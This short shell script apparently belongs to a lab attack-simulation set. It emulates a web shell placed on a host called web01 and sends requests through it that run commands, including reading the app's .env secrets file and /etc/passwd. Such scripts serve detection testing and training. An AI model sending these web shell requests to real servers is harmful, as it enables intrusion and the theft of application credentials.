#!/bin/sh
# A web shell dropped on web01, then commands run through it, including reading the app's secrets (T1505.003).
STEP_TOTAL=2; . /lab/attacks/lib.sh
use_ip
shell=$(pick 1 uploads/cmd.php uploads/up.php images/avatar.php)
step "Planting a web shell at /$shell"
hit "/$shell?cmd=id"
step "Running commands through the web shell"
for c in whoami "uname+-a" "cat+/var/www/.env" "cat+/etc/passwd" "ls+-la+/var/www"; do
    hit "/$shell?cmd=$c"; nap
done
say "web shell active on web01; app secrets read"
done_attack "web shell finished"
